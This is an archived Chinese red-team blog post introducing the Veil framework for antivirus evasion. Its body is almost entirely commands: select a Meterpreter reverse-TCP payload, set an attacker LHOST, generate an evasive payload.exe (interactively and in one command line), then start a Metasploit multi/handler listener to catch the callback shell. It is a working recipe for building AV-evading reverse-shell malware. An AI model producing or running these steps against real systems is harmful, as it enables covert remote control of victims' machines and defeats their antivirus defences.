---
title: Veil免杀入门
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/13/Veil%E5%85%8D%E6%9D%80%E5%85%A5%E9%97%A8
published_at: '2024-01-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 恶意代码
summary: Veil免杀入门启动： 1veil 使用Evasion工具： 1use Evation 查看支持的攻击载荷： 1list 选择攻击载荷： 1use cs/meterpreter/rev_tcp.py 查看配置信息并配置： 12optionsset
  LHOST 192.168.29.134 生成攻击载荷： 1genera...
license: 版权归原作者所有
content_hash: sha256:223f3d01367e9960a3d1c68262f39d90ff5fd2a94fbcae218106da95cd380f55
---

> **原文标题**：Veil免杀入门
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/13/Veil%E5%85%8D%E6%9D%80%E5%85%A5%E9%97%A8>
> **发布日期**：2024-01-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

启动：

```bash
veil
```

使用Evasion工具：

```
use Evation
```

查看支持的攻击载荷：

```
list
```

选择攻击载荷：

```
use cs/meterpreter/rev_tcp.py
```

查看配置信息并配置：

```
options
set LHOST 192.168.29.134
```

生成攻击载荷：

```
generate
```

生成可执行文件payload.exe。

还有另一种生成方式，直接使用命令行生成：

```bash
veil -t Evasion -p cs/meterpreter/rev_tcp.py --ip 192.168.195.150 --port 4444
```

在MSF设置监听：

```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.29.134
exploit
```

成功启动Meterpreter会话。
